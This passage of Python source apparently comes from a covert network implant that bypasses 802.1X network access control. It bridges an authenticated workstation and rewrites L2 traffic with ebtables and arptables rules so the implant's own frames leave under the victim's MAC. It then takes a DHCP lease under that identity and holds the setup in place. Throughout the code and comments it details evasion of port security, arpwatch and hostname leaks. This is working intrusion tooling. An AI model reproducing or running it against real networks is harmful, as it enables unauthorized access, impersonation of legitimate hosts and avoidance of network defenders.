        `_sweep_own_rules`' ruling -- name what you installed and delete
        that -- applied to the six NAT rules and not to these four.

        **And it is not guarded, which is a measured trade and not an
        oversight.** An in-memory ledger would be wrong in the worse
        direction: `stop()` is reached on a *fresh* object after a
        restart, where the flag is False while rules a previous process
        installed are still in the kernel -- so a guard would leave this
        implant's own egress dropped on the bridge and both member
        interfaces across exactly
        the restart that was meant to recover it. `iptables` has no way
        to say who added a rule, so there is no precise answer; this
        file's own order of harms settles it, two screens down: "The
        downstream host losing EAPOL forwarding is bad; the implant
        losing its own egress with no way back is worse."

        The residual is therefore: a teardown that installed nothing
        removes the **first** `-A OUTPUT -o <iface> -j DROP` matching
        each of these four specs, whoever added it. The interfaces are
        this implant's own tap ports, so an operator's identical rule on
        one of them is the case, and `docs/WAY_OUT.md` lists it.
        """
        logger.info("Going live — removing OUTPUT DROP rules")
        for command, spec in self._silence_rules():
            _run_quiet(f"{command} -D {spec}")

    def _routes_a_default_through(self, gateway: str) -> bool:
        """Whether the main table still has a default via `gateway`.

        **The question an exit status cannot answer.** `ip route del`
        returns non-zero both for "I refused" and for "there was
        nothing there", and `ip route replace` makes the second case
        the *normal* one for any gateway but the newest -- measured on
        a real bridge, where the del of a superseded default answers
        "RTNETLINK answers: No such process". A teardown that recorded
        residue from that status claimed a route nobody had, which is
        the ledger lying in the direction that never converges.

        **Unfiltered, like `_displaced_routes`, and for the two reasons
        that function's docstring already gives.** The first version of
        this read `ip route show default dev <bridge>` and then asked
        `_route_through` for the device -- and a `dev`-filtered read
        **does not print the `dev` token**, because the device is the
        filter, so the device test failed on every line the command can
        produce and the function could only ever answer `False`.
        Measured: `ip route show default dev br0` prints
        `default via 10.77.0.10`, while `ip -4 route show default`
        prints `default via 10.77.0.10 dev br0`. The same read also
        cannot see a multipath route at all -- measured, it printed
        nothing for a default whose legs are on `dummy0` and `br0`.
        Both facts are stated as measured in `_displaced_routes` ten
        screens above, which is why that function reads
        `ip route show table all` unfiltered.

        `check=False`, because `_run` defaults to `check=True` and
        raises: a missing bridge made this propagate out of `stop()`
        past every remaining step -- the host's address, the sysctls,
        the MAC restore, the bounce and the replay -- and the operator
        got "failed" with an **empty** `_teardown_left`. Measured:
        `ip route show default dev nosuchdev` exits 1. With the raise
        gone the "unknown is not absent" branch below is reachable,
        which it was not before.

        Read through `_route_entries`, so a multipath default is one
        spec rather than a head line and some orphaned legs, and
        matched on the **whole** spec: slicing at the first ` dev `
        made a multipath default whose bridge leg is not first read as
        absent. `_route_through` compares the device as a device and
        not as text, because `dev br0` and `dev br01` are two devices.
        """
        found = []
        for family in ("-4", "-6"):
            done = _run("ip %s route show default" % family, check=False)
            if done is None or done.returncode != 0:
                # **Unknown is not absent.** A reading that failed must
                # not be reported as "the route is gone": the whole
                # point of this ledger is that it never claims more
                # than it knows.
                logger.warning(
                    "nac_bypass: the main table could not be read back "
                    "(%s), so whether the default via %s is still there "
                    "cannot be said; it is recorded as left",
                    family, gateway)
                return True
            found.extend(_route_entries(done.stdout or ""))
        for spec in found:
            # **A token comparison.** `"via %s" % gateway` as a
            # substring is a *prefix* match: `via 10.77.0.1` is in
            # `via 10.77.0.10`, so an operator's own default through a
            # neighbouring address made this rung's route read as still
            # present, and the teardown recorded residue that was not
            # there and never converged. Measured.
            words = spec.split()
            for index, token in enumerate(words[:-1]):
                if token == "via" and words[index + 1] == gateway \
                        and _route_through(spec, (self.bridge,)):
                    return True
        return False

    def _adopt_displaced(self, where):
        """Merge the routes through the bridge into the ledger.

        **The one reader of "is this route mine".** This merge happens
        at three places -- `apply_rewrite_rules`, `configure_network`
        and `stop()` -- and the filter was delivered to `stop()` alone.
        Reproduced on a real bridge in a privileged container, two
        climbs with different gateways: `apply_rewrite_rules` adopted
        `default via <this rung's gateway> dev br0` as the operator's,
        the teardown replayed it **after** the host's own, and since
        `ip route replace` makes the last default win the table ended on
        the victim's gateway with the host's default gone -- every later
        stop repeating it, so the teardown could never converge. That is
        word for word the harm the comment in `stop()` describes about
        the site that *was* fixed.

        `_displaced_routes` has no "is this mine" filter of its own: it
        reads every default and every route through the bridge, and this
        rung's own `ip route del` runs earlier in `stop()`, so a refusal
        leaves the rung's route in the table for the merge to find.

        Filtered on **every** gateway this object has routed through and
        not only the newest, because the route a refused `del` leaves
        behind is the older one.
        """
        mine = set()
        for gateway in self._routes_taken:
            mine.add("default via %s dev %s" % (gateway, self.bridge))
        if self._route_taken:
            # **And the newest one explicitly.** `_routes_taken` is
            # appended by `configure_network`, so a code path (or a
            # fixture) that set `_route_taken` without going through it
            # would otherwise fall outside the filter. The two readings
            # answer the same thing for an ordinary climb; keeping both
            # means the filter never depends on which of them was
            # written first.
            mine.add("default via %s dev %s"
                     % (self._route_taken, self.bridge))
        for leg in _displaced_routes(self.bridge):
            if leg[1] in mine:
                logger.debug(
                    "nac_bypass: %s is this rung's own route, so it is not "
                    "recorded as displaced (%s)", leg[1], where)
                continue
            if leg not in self._route_displaced:
                self._route_displaced.append(leg)

    def _bridge_mac(self):
        """The bridge's current address as the kernel reports it, or None.

        Read from sysfs rather than parsed out of `ip link`: one file,
        no formatting to follow, and nothing to go wrong on a device
        where `ip` is missing -- which is one of the cases this exists to
        notice.
        """
        try:
            with open("/sys/class/net/%s/address" % self.bridge) as handle:
                return handle.read().strip().lower() or None
        except OSError:
            return None

    def apply_rewrite_rules(self):
        """Set up ebtables + iptables so the implant can originate traffic.

        Returns whether it did. **A bridge that would not take the
        address stops the sequence here**: the read-back below was added
        to keep `_phase` honest, and the rules then went in anyway -- all
        nine of them, including an ebtables SNAT on the switch-facing
        port that matches *because* the rename failed. So the identity
        was taken while the one durable record of that irreversible move
        said it had not been, with the restore path disarmed and the
        one-shot spent. The error message said as much -- "the rewrite
        rules below describe something that did not happen" -- and then
        ran them.
        """
        if not self.victim_mac:
            logger.error("Cannot apply rules without victim MAC")
            return False
        logger.info("Phase 3 — applying L2/L3 rewrite rules")
        self._phase = "spoofing"

        self._go_silent()
        # From here there is something in the tables, so a teardown is
        # not a no-op. Set after `_go_silent` and not before it, because
        # those four DROP rules are the first thing this sequence
        # installs. `_rewrite_attempted` is never cleared -- it answers
        # "was the bridge ever asked" for the rung-4 deadline's record --
        # and `_installed` is cleared by `stop()`, because it answers "is
        # there anything to undo" for the teardown.
        #
        # Moving these lines *above* `_go_silent()` is a mutation no test
        # can kill, and it is recorded here rather than engineered away:
        # `_go_silent` goes through `_run_quiet`, which swallows
        # everything, so it cannot raise -- and nothing observes this
        # object between the two statements. The order is still the right
        # one to write, because the claim the flags make is "something is
        # installed".
        self._rewrite_attempted = True
        self._installed = True

        # **Still raised, and the reason has changed.** This was for
        # the three `iptables -t nat SNAT` rules, which are gone: the
        # six rules left are `ebtables` and `arptables`, and neither
        # needs it. What it is kept for is the *host's* forwarded
        # traffic reaching this device's `iptables` chains, which
        # `bridge_tap` states as its own contract and which an operator
        # may be relying on. It is restored to **what it was**, not to
        # a default, so a build that had it off gets it back off.
        # Write state file so bridge_tap._sync_bridge_nf() preserves this setting.
        #
        # **And remember what it was**, because the teardown wrote 0 --
        # not "what it was" -- so an operator who had it on had it turned
        # off by a rung-4 attempt, including a refused one. Same ruling as
        # `keep_addr_on_down` two screens down: a teardown puts a setting
        # back, it does not choose one.
        self._bridge_nf_was = _sysctl_value("net.bridge.bridge-nf-call-iptables")
        _run_quiet("sysctl -w net.bridge.bridge-nf-call-iptables=1")
        try:
            from pathlib import Path
            Path("/tmp/.raccoon_bridge_nf_state").write_text("1")
        except Exception:
            pass

        # Spoof the bridge MAC to match the victim
        #
        # **The last place a refusal can still be free**, and the reason
        # this check is here as well as twice in `_run_sequence`: nothing
        # below reads `_running`, so a caller that refused while this
        # method was running had the identity taken anyway -- the bridge
        # re-addressed, nine rules in, `dhclient` out under a host
        # nothing priced. The way out's rung 4 refuses from a 1 Hz poller
        # in two places, the restore that finds a different host on the
        # port and the deadline, and `victim_mac` is set immediately
        # before a capture that can end inside one poll period. So the
        # window is the ordinary climb and not a corner.
        if not self._running:
            logger.info(
                "NAC bypass was stopped before any rewrite rule went in, "
                "so nothing was changed and everything this sequence "
                "installed is being torn down")
            self.stop()
            return False

        # **The bridge keeps its own MAC, and for a round it did not.**
        # `ip link set dev <bridge> address <victim>` stood here, with a
        # read-back, a `keep_addr_on_down` rescue and a bridge bounce
        # around it. Measured on a real kernel with *only* that one
        # change and every rule table empty: the host had **0%** packet
        # loss with the implant's own MAC on the bridge, **100%** with
        # the host's, and 0% again when it was put back -- because a
        # Linux bridge delivers frames addressed to its own MAC up the
        # local stack and never forwards them. The kernel says so:
        # `br0: received packet on d0 with own address as source
        # address`. EAPOL is a group address and still crossed, so the
        # authenticated host stayed *authenticated* and became
        # unreachable, which the module docstring claimed could not
        # happen ("while still forwarding the victim's real traffic
        # transparently").
        #
        # And it bought nothing the rules below do not: with the bridge
        # keeping its own MAC, the two `ebtables snat` rules sent this
        # implant's own frames out under the host's MAC **3 of 3**,
        # counter `pcnt = 5`, while the host kept 0% loss. What the MAC
        # change really served was the *inbound* half, and the
        # `PREROUTING dnat` beside it did that by taking the host's
        # frames away from it. `configure_network` installs an inbound
        # rule keyed on **this implant's own address** instead, so the
        # host's traffic is never matched. Measured end to end: implant
        # 0% loss, host 0% loss, and the router's table holding one MAC
        # with two addresses.
        #
        # So there is no MAC to take back, no bounce, no route to
        # rescue from it, and no read-back: nothing here can half-fail.
        self._adopt_displaced("apply_rewrite_rules")

        if not self._running:
            logger.info("NAC bypass was stopped before any rewrite rule "
                        "went in; the bridge remains transparent")
            self.stop()
            return False

        # **The address the snat rules must match is the bridge's.**
        # They matched `implant_mac`, which `discover_hosts` reads from
        # the *upstream* NIC -- and the bridge used to wear the victim's
        # MAC by then, so neither rule could ever match a frame this
        # implant originated. Measured: the second one's counter was 0.
        bridge_mac = self._bridge_mac()
        if not bridge_mac or bridge_mac == self.victim_mac:
            logger.error(
                "The bridge's own MAC reads %r, which is nothing this "
                "sequence can rewrite from: no rule has been applied and "
                "everything installed so far is being torn down",
                bridge_mac)
            self.stop()
            return False
        self._rewrite_from = bridge_mac
        self._phase = "spoofed"

        # ── the rules, and there are six of them ──
        #
        # **This object's own rules go first, not the table.** `ebtables
        # -t nat -F` here flushed every NAT rule on the device before
        # adding its own -- an operator's, or an earlier module's --
        # which is a side effect nothing records and nothing undoes.
        # Deleting what this object installs is what the flush was
        # actually for: a repeat must not leave two copies.
        self._drop_own_nat_rules()

        # Outbound: this implant's own frames leave under the host's
        # MAC. The switch-facing port is the one that carries them --
        # measured, `pcnt = 5` there and `pcnt = 0` on the bridge in
        # every run, because a locally-originated frame is `-o` the
        # bridge only when something is bound to the bridge itself as a
        # non-forwarding path. The second rule stays as a cheap
        # backstop and is named here so nobody reads its zero counter
        # as a defect.
        # **From the same lists `reconcile` re-installs from**, which
        # these were literals beside. Two copies of a rule's text drift:
        # the sweep's shape is derived from the fields these name, and a
        # rule the sweep cannot recognise is a rule nothing deletes.
        for rule in self._outbound_rules() + self._arp_mangle_rules():
            _run_quiet("%s -A %s" % rule)

        # **The fact a teardown cannot take back**, recorded here and
        # nowhere else: the switch has now seen this implant's frames
        # under the host's MAC. `_phase` cannot answer it afterwards --
        # a refused start and a failed `configure_network` both end at
        # `"idle"` through `stop()` -- and `_rewrite_attempted` cannot
        # either, because it is set before any rule goes in and so
        # covers both. `main.py`'s deadline writes the one durable
        # statement about this rung from it, and with one flag for two
        # states it said "nothing was rewritten" about a sequence that
        # had rewritten five things.
        self._rules_applied = True

        # **And the member ports stop speaking IPv6 for themselves.**
        # The four rules above cover everything the *bridge* sends: a
        # frame from `br0` carries the bridge's own MAC and is rewritten
        # to the host's. A frame the kernel emits on an enslaved member
        # port carries **that port's** MAC and never traverses the
        # bridge's netfilter hooks at all -- so no rule here can reach
        # it. Measured on a real bridge after the sequence went active
        # and the switch-facing port was flapped: eight frames under
        # the port's own address, MLD reports, a neighbour solicitation
        # and a router solicitation, because each member port keeps its
        # own `fe80::` while enslaved. On a port with port security or
        # sticky MAC a second source address *is* the violation, and
        # this page tells the operator to expect `arpwatch` instead.
        #
        # `_go_silent`'s `ip6tables` rules cover exactly this traffic
        # and `_go_live` removes them, so the window they guard closes
        # before the bypass becomes permanent. Disabling IPv6 on the two
        # ports closes it for good, and the previous value is restored
        # by `stop()`. The bridge keeps its own IPv6: its frames are
        # rewritten.
        #
        # **What is measured here and what is not.** The leak was
        # measured on a bridge whose ports each held a `fe80::` while
        # enslaved -- eight frames under the port's own address after
        # the switch-facing port was flapped. That this flag is set on
        # both ports and put back by the teardown is measured. That it
        # *stops* those frames is the kernel's documented behaviour
        # (`disable_ipv6` removes every IPv6 address from the device)
        # and is **not** measured here: an enslaved port in the
        # container used for this emitted no IPv6 at all, with the flag
        # either way, so the before-and-after could not be staged.
        self._ipv6_was = dict(self._ipv6_was or {})
        for device in (self.upstream, self.downstream):
            was = _ipv6_read(device)
            if was is None:
                # Nothing to put back, and nothing to turn off either:
                # a device without the knob has no IPv6 to leak.
                continue
            if not _ipv6_write(device, "1"):
                logger.warning(
                    "nac_bypass: IPv6 could not be turned off on %s, so "
                    "that port may still send neighbour and multicast "
                    "frames under its own MAC -- a second source address "
                    "on this port", device)
                continue
            self._ipv6_was.setdefault(device, was)

        # ── inbound: everything for this MAC that is not the host ──
        #
        # The rules above make the router learn **every** address this
        # bridge holds at the host's MAC, so its answers arrive
        # addressed to the host and the bridge forwards them
        # downstream. These two rewrite the destination MAC back.
        #
        # **Negated on the host's address, not keyed on this implant's
        # own.** Two earlier shapes were wrong in opposite directions:
        # `-s <gateway_mac> -d <victim_mac>` took *every* frame the
        # router sent the host, and `--ip-dst <own lease>` took only
        # one address. Measured with the second: the operator's
        # documented management address on `br0` went from 0% packet
        # loss to **100%** the moment this rung fired, and the
        # operator's packets for it were delivered to the authenticated
        # workstation's NIC. And because the lease is only known one
        # phase later, those rules could not be named by any other
        # process: measured over two boots with a one-address pool,
        # neither the delete-before-add nor the teardown could see the
        # first boot's pair, and when the segment's DHCP recycled that
        # address to the authenticated host the host lost the network
        # in both directions -- 100% each way, 0% again with just those
        # two rules deleted.
        #
        # `! --ip-dst <victim_ip>` fixes both. Everything addressed to
        # the host's MAC that is **not** for the host's own address is
        # this implant's, whichever of its addresses it is; the host's
        # own traffic carries its own address and is never matched. And
        # both terms are known at discovery, so any later process can
        # name these rules and delete them.
        #
        # **Both protocols**, because either alone is half a path:
        # measured, with only the IPv4 rule the router's ARP reply for
        # this implant's address went to the host and the ping was 100%
        # packet loss. An ARP *request* needs no rule -- it is
        # broadcast, which the bridge delivers locally anyway.
        for rule in self._inbound_rules():
            _run_quiet("%s -A %s" % rule)
        # Whatever the bridge holds **now** -- an operator's management
        # address, typically. `configure_network` adds the pair for the
        # lease once DHCP has named it.
        #
        # **And there is no `iptables SNAT` any more.** Three rules
        # rewrote this implant's source address to the host's, so the
        # two shared one address and the inbound half could only be
        # separated at L2 -- which is what took the host off the air.
        # The implant has its own lease now, so nothing is shared and
        # nothing needs rewriting at L3.

        self._go_live()

        # **"can", not "does".** This said "NAC bypass active" here,
        # one phase before `_phase` becomes `"active"` -- measured, it
        # was logged for a sequence that was then torn down because
        # `configure_network` could not give the bridge an address. The
        # rules really are in at this point; what is not yet true is
        # that anything can leave.
        logger.info("The rewrite rules are in: this implant's own frames "
                    "now leave under %s. Whether anything can leave at "
                    "all is decided next, by DHCP",
                    self.victim_mac)
        # **And say so.** This fell off the end returning None, which
        # `_run_sequence`'s new `if not self.apply_rewrite_rules(): return`
        # read as a failure -- so on every *successful* take the sequence
        # stopped before `configure_network`, and the bridge was left
        # with the host's MAC, nine rewrite rules, and no address and no
        # default route. `bridge_tap.setup_bridge` gives it none either,
        # so that call is the only thing in this implant that ever
        # addresses the bridge: the one irreversible move on the ladder
        # was made, the one-shot spent, the record saying it worked, and
        # the channel the whole feature exists to restore absent.
        return True

    def configure_network(self) -> bool:
        """Give the bridge an IP address (DHCP or static victim IP).

        **Whether it did.** This answered `None` on all four paths --
        three of them saying "the identity is taken and nothing can
        leave under it" -- and `_run_sequence` discarded it. So the
        whole irreversible rung finished, `_phase` stayed `"active"`,
        and `main.py` read that phase as its one durable statement that
        the move worked: `trigger.taken(..., started=True)`, the
        operator line "this implant's traffic now leaves as <host>",
        the restore armed to re-run the sequence at every boot, the
        one-shot spent -- over a bridge with the host's MAC and no
        address, or an address and no default route. The only
        contradicting evidence was one ERROR line in a journal nobody
        can reach.
        """
        # **DHCP only, because nothing else on this wire is
        # authoritative.** A static arm stood here, deriving the mask
        # from the host's address and a gateway the capture had named.
        # Seven review rounds each found a topology that defeated the
        # test deciding which MAC forwards, and the reason is
        # structural: ARP and a SYN capture cannot determine the host's
        # netmask, so "off-segment" is undecidable and every
        # discriminator built on it is defeatable. The last pair --
        # "two or more distinct destinations" and "owns an address that
        # is none of them" -- both fall to an ordinary file server with
        # an IP alias, measured end to end at 100% packet loss.
        #
        # The DHCP server states the router in option 3 and the mask in
        # option 1. That is a statement by the network about itself,
        # and it is the only one a device on a wire can get. When it
        # fails, this answers False and `_run_sequence` tears the
        # sequence down rather than recording a take.
        address = gateway = ""

        if not address:
            # **`if not address` and not `else`**, so this arm is the
            # fallback for a static pair this sequence does not believe
            # as well as for one it never had.
            # **"as" was wrong and is gone.** The Ethernet source of
            # this exchange is the host's MAC -- the rewrite rule puts
            # it there -- while the BOOTP `chaddr` field is the
            # bridge's own, because `dhclient` fills it from the
            # interface. Measured: the server's log and lease database
            # record the bridge's MAC, the one the switch never sees on
            # that port. Where `ip dhcp snooping verify mac-address` is
            # on, that mismatch drops the exchange and this rung gets
            # no lease -- which is the safe direction, and why the
            # rewrite is not lifted for DHCP: sending it under the
            # bridge's own MAC would put a second MAC on an 802.1X
            # port, and a port-security violation takes the
            # authenticated host's network down with this implant's.
            logger.info("Asking DHCP for this implant's own address, mask "
                        "and router on %s. The frames leave under %s; the "
                        "client's own hardware field carries %s",
                        self.bridge, self.victim_mac, self._rewrite_from)
            # **Its own pid and lease files, one attempt, and no script.**
            #
            # The files, because both of this feature's DHCP clients used
            # dhclient's defaults and so shared `/var/run/dhclient.pid`
            # -- and `dhclient -r` ends whatever that file names. The
            # radio rung runs a client of its own and can run *after*
            # this one, so the release in `stop()` ended the radio's
            # client and left this one, which leased the host's address
            # back twenty seconds after the teardown whose line says the
            # bridge is transparent again.
            #
            # `-1` rather than `-nw` for the *timeout*: `-1` tries
            # once and exits, so the sequence's deadline is bounded by
            # this call and not by a client that retries for ever.
            #
            # **It does not avoid the daemon, and this comment used to
            # claim it did.** Measured: `dhclient -1 ... br0` leaves
            # `pid <n> ppid 1` running, and it renews. `-nw` only
            # detaches *earlier*. So the daemon is a fact to handle
            # rather than one to deny, and two things handle it:
            #
            #   * `reconcile` reads this lease file again every tick, so
            #     a renewal onto a **different** address moves the
            #     bridge's address with it. Without that, this implant
            #     squatted an address the server had freed -- measured,
            #     and when the segment then handed that address to the
            #     authenticated host, the host could not use it at all
            #     and this implant answered its ICMP and ARP (counters
            #     21 and 9 on the stale pair);
            #   * `stop()` releases through the same `-pf` file, which
            #     is what ends the daemon.
            #
            # `-sf /bin/true` and the lease read by hand, because
            # dhclient's own script answers a **release** with
            # `ip -4 addr flush dev <iface>` -- every address on the
            # bridge, including the one `configs/raccoon.yaml` tells an
            # operator to manage this implant on, with nothing able to
            # put it back. The same script is also what rewrote
            # `/etc/resolv.conf`, which the page had to list as a residue
            # nothing could undo; with no script there is nothing to
            # undo.
            got = _run_quiet(
                # `-cf /dev/null` for the reason the radio rung states
                # in full: Debian's dhclient.conf sends the system
                # hostname in option 12, measured, so this sequence
                # announced the implant's cover name as the identity it
                # had just taken -- a second name for the host's own MAC
                # on the network that authenticated it.
                f"dhclient -1 -cf /dev/null -sf /bin/true "
                f"-pf {_NAC_DHCP_PID} "
                f"-lf {_NAC_DHCP_LEASE} {self.bridge}",
                timeout=_NAC_DHCP_TIMEOUT,
            )
            # **Gated on the client's own answer**, which this discarded.
            # `-1` exits 2 having obtained nothing, and the lease file
            # outlives a unit restart -- `/run` is cleared by a reboot and
            # `raccoon-implant.service` restarts always, with the rung-4
            # restore re-running this sequence at every start. So a failed
            # acquire read the *previous* run's record, which `dhclient
            # -r` leaves in place complete with its address and router,
            # and installed an address the server believes is free onto an
            # 802.1X port under the host's MAC -- then pointed the
            # device's only default route at a gateway it had just spent
            # sixty seconds proving it could not reach. `_egress_radio`
            # gates the identical read on the identical exit code twenty
            # lines of comment away.
            if not got:
                logger.error(
                    "dhclient obtained no lease on %s, so nothing was "
                    "configured: the identity is taken and nothing can "
                    "leave under it. Any record left in %s is a previous "
                    "run's and is not used",
                    self.bridge, _NAC_DHCP_LEASE)
                return False
            self._lease_taken = True
            leased, prefix, router = _lease_fields(_NAC_DHCP_LEASE)
            if leased and leased == self.victim_ip:
                # **The one lease that must be refused.** The server
                # answered with the address the host already holds --
                # a relay that reads the Ethernet source, which is the
                # host's MAC because the `snat` rules put it there.
                # Taking it makes the implant and the host a duplicate
                # pair, which is the conflict this rung stopped sharing
                # one address to avoid.
                logger.error(
                    "DHCP offered %s, which is the address the host "
                    "already holds, so taking it would be a duplicate: "
                    "nothing was configured and the sequence is being "
                    "torn down", leased)
                return False
            if not leased or not router:
                logger.error(
                    "The DHCP lease named no address and gateway this "
                    "sequence could use, so %s has neither: the identity "
                    "is taken and nothing can leave under it",
                    self.bridge)
                return False
            address, gateway = "%s/%d" % (leased, prefix), router
            logger.info("DHCP lease %s gw %s on %s",
                        address, gateway, self.bridge)

        # **What `ip route replace` is about to delete**, added to what
        # the bridge bounce already took, so that `stop()` can put both
        # back. `replace` deletes whatever default route the main table
        # holds -- which can be this implant's own way off the box -- and
        # a teardown that deleted only the route it added left the device
        # with none at all: "the predecessor design's hardest anti-goal",
        # in this project's own words, reached by the teardown. `add`
        # instead is not the answer either: it fails with "File exists"
        # and then nothing leaves under the identity this rung just took.
        self._adopt_displaced("configure_network")

        # `replace` and not `add`, and **no flush**. The flush that stood
        # here deleted every address on the bridge; `replace` is also what
        # makes a second run idempotent, and the restore runs one at every
        # boot.
        _run_quiet(f"ip addr replace {address} dev {self.bridge}")
        # **And the route's answer is read.** It was discarded, so a
        # refused `ip route replace` -- which a gateway off the bridge's
        # prefix produces, measured -- still recorded the route as
        # installed and let the sequence report a take that had no way
        # out. The address is still remembered either way: it is on the
        # bridge, and `stop()` has to take it off.
        routed = _run_quiet(f"ip route replace default via {gateway} "
                            f"dev {self.bridge}")
        # **Remembered, because `stop()` has to undo exactly this.** Not
        # re-derived there from `victim_ip`: a teardown that guessed would
        # delete an address this method never added, and on the DHCP arm
        # there is no `victim_ip` to guess from at all.
        self._address_taken = address
        if not routed:
            logger.error(
                "nac_bypass: the default route via %s was refused on %s "
                "with %s on it, so this implant has the host's identity "
                "and no way out. A gateway outside the bridge's prefix is "
                "the usual cause; the teardown has nothing to undo here "
                "because nothing was installed", gateway, self.bridge,
                address)
            return False
        self._route_taken = gateway
        if gateway not in self._routes_taken:
            self._routes_taken.append(gateway)

        # **And the inbound pair for the address DHCP just named.**
        # `apply_rewrite_rules` installed one pair per address the
        # bridge already held; this one did not exist then. See
        # `_inbound_rules`.
        # **Only if it is not already there.** `apply_rewrite_rules`
        # installs one pair per address the bridge *already holds*, and
        # the bridge can already hold this one: a non-graceful restart,
        # or a `stop()` whose `ip addr del` was refused and kept as
        # residue. Measured, one sequence run then produced two
        # identical pairs -- the footprint `_rule_sweeps` exists to
        # prevent, and enough to inflate the rule count until `intact`
        # read true over a rung whose outbound half was gone.
        self._install_missing_pairs([address.split("/")[0]])
        return True

    # ── Lifecycle ──

    def start(self):
        """Run the full NAC bypass sequence in a background thread."""
        self._running = True
        self._stopped.clear()
        t = threading.Thread(target=self._sequence_then_hold, daemon=True,
                             name="nac-bypass")
        t.start()

    def _sequence_then_hold(self):
        """The sequence, and then the reconciler, in one thread.

        The thread `start()` spawns is free the moment the sequence
        ends, and the rung needs holding from exactly that moment: see
        `_hold_the_rung`. A second thread would be one more thing to
        leak, and the loop cannot live at the end of `_run_sequence`
        because that method is also called directly.
        """
        self._run_sequence()
        if self._phase == "active":
            self._hold_the_rung()

    def _run_sequence(self):
        try:
            self.enable_eapol_forwarding()

            logger.info("Waiting %ds for 802.1X auth to complete...",
                        _NAC_AUTH_PAUSE)
            time.sleep(_NAC_AUTH_PAUSE)

            if not self._running:
                logger.info("NAC bypass was stopped before discovery; the "
                            "bridge remains transparent")
                return

            if not self.discover_hosts():
                logger.error("Host discovery failed — bridge remains transparent")
                return

            # **`stop()` can stop it, and this is what makes that true.**
            # `stop()` sets `_running` false and tears down whatever is
            # installed; nothing here read the flag, so a caller that
            # stopped the bypass during discovery -- which runs tcpdump
            # for up to a minute after the MAC is known -- had the rules
            # applied afterwards anyway, on the identity it had just
            # refused. The way out's rung 4 restore does exactly that
            # when it finds a different host on the port than the one its
            # arithmetic priced, and the refusal was a no-op.
            if not self._running:
                logger.info("NAC bypass was stopped after discovering %s, "
                            "so no rewrite rule was applied and this "
                            "implant's own MAC is unchanged", self.victim_mac)
                return

            if not self.apply_rewrite_rules():
                return
            # One more read, because `configure_network` is the other
            # half of taking the identity: it puts the host's own address
            # and default route on the bridge when discovery learned
            # them, and asks DHCP for one as that host when it did not.
            # A refusal that landed between these two calls was a refusal
            # that still did that.
            if not self._running:
                logger.info(
                    "NAC bypass was stopped once the rewrite rules were in, "
                    "so no address was requested as %s and everything is "
                    "being torn down", self.victim_mac)
                self.stop()
                return
            # **And its answer is read.** It was discarded, and it
            # reports failure on four paths -- no lease, a lease naming
            # no usable pair, a default route the kernel refused, and a
            # static pair whose derived netmask is wider than any
            # segment. Each of those leaves the bridge wearing the
            # host's MAC with no way to use it, and `_phase` was still
            # `"active"`, so `main.py` wrote `started: true`: the one
            # durable record of the irreversible move saying it worked,
            # the restore armed to re-run the sequence at every boot,
            # the one-shot spent, and the operator told "this implant's
            # traffic now leaves as <host>".
            #
            # `stop()` and not a bare `return`, for the reason the
            # read-back failure above gives: it ends at `_phase =
            # "idle"` with this implant's own MAC back on the bridge,
            # which is both the honest record and the smaller residue
            # than the host's MAC on a port with no traffic to justify
            # it. A teardown that cannot finish answers `"failed"` and
            # says what it left.
            if not self.configure_network():
                logger.error(
                    "nac_bypass: the identity was taken and the bridge "
                    "could not be given an address and a route to use it "
                    "with, so the sequence is being torn down rather than "
                    "recorded as a take: nothing would have left under %s",
                    self.victim_mac)
                self.stop()
                return

            # **Told, not trusted.** This sat inside the blanket `except`
            # below, after the identity had been taken and `_phase` set
            # to `"active"` -- so any notifier raise, a misconfigured
            # webhook or a missing dependency in a trimmed venv, made
            # the journal's last line read "NAC bypass failed: No module
            # named 'requests'" about a sequence that had taken the
            # host's identity. Measured. `main.py:_watch` still wrote
            # `trigger.taken(..., started=True)`, so the record and the
            # log contradicted each other on the one irreversible move
            # -- and the log is what an operator reads first.
            try:
                from software.notifications import get_notifier
                notifier = get_notifier()
                if notifier:
                    notifier.notify(
                        "nac_bypass",
                        "NAC bypass active",
                        victim_mac=self.victim_mac,
                        victim_ip=self.victim_ip or "unknown",
                        router=self._route_taken or "unknown",
                    )
            except Exception as exc:
                logger.warning(
                    "nac_bypass: the identity was taken and the "
                    "notification could not be sent (%s). The sequence "
                    "itself succeeded", exc)

            # **Here, and not before `configure_network`.** See the
            # `"spoofed"` phase in `apply_rewrite_rules`: `main.py`
            # reads this as the one durable statement that the move
            # worked, so it may only be true once the bridge has an
            # address and a route to use the identity with.
            self._phase = "active"
            logger.info("NAC bypass sequence complete")
        except Exception as e:
            logger.error("NAC bypass failed: %s", e, exc_info=True)
            return
        # **And then this thread holds the rung**, which nothing did.
        # Everything above buys state in the kernel that other things
        # change -- this device's own boot re-randomises the bridge's
        # MAC, `dhclient`'s daemon renews, an operator or DHCP gives
        # the bridge another address, `watchdog.restart_bridge` deletes
        # the bridge outright -- and once `_phase` is `"active"`
        # `main.py` puts the object in `components` and never looks at
        # it again. So four separate measured Criticals were one
        # missing component. See `reconcile`.
        #
        # Outside the `try` above, so a reconcile that raises cannot
        # make the journal's last line read "NAC bypass failed" about a
        # sequence that took the identity -- the same ruling the
        # notifier's `try` fifteen lines up was written for.
        #
        # **And in `start()`'s thread rather than at the end of this
        # method**, because this method is also called directly -- by
        # five tests, and by anything that wants the sequence without
        # the loop. A loop on the end of it blocks its caller for the
        # life of the rung.

    def _hold_the_rung(self):
        """Reconcile every `_NAC_RECONCILE_EVERY` seconds until stopped.

        **The sequence's own thread**, which is free the moment the
        sequence ends, rather than a second thread to leak or a caller's
        loop to forget: `main.py`'s poller drops its reference to this
        object as soon as `_phase` is `"active"`.

        The wait is an `Event`, so `stop()` ends it in the same
        instant rather than leaving a torn-down object reconciling for
        the rest of a sleep -- and a tick that raises is logged and the
        loop goes on, because one unreadable chain is not a reason to
        stop holding the rung.
        """
        while not self._stopped.wait(_NAC_RECONCILE_EVERY):
            if not self._running:
                return
            try:
                self.reconcile()
            except Exception as exc:
                logger.error(
                    "nac_bypass: the reconciler raised %s, so this rung is "
                    "whatever the kernel has: the next pass tries again",
                    exc, exc_info=True)

    def _outbound_rules(self):
        """The two `POSTROUTING snat` rules, as `(command, spec)`.

        **An add-list, and there is no delete-list any more.** This
        method was the ledger both the install and the teardown read --
        "name what you installed, and delete that", the ruling
        `_displaced_routes` makes about the main table's default and
        `_RADIO_RULE_PREF` makes about table 100's rules, because the
        teardown used to be `ebtables -t nat -F` plus `iptables -t nat
        -F`: a flush of two whole tables on a device where nothing
        reserves them, taking an operator's `-j MASQUERADE` for their
        own uplink or a `DNAT` for a listener with it, and **the only
        record of a flushed rule is the rule**.

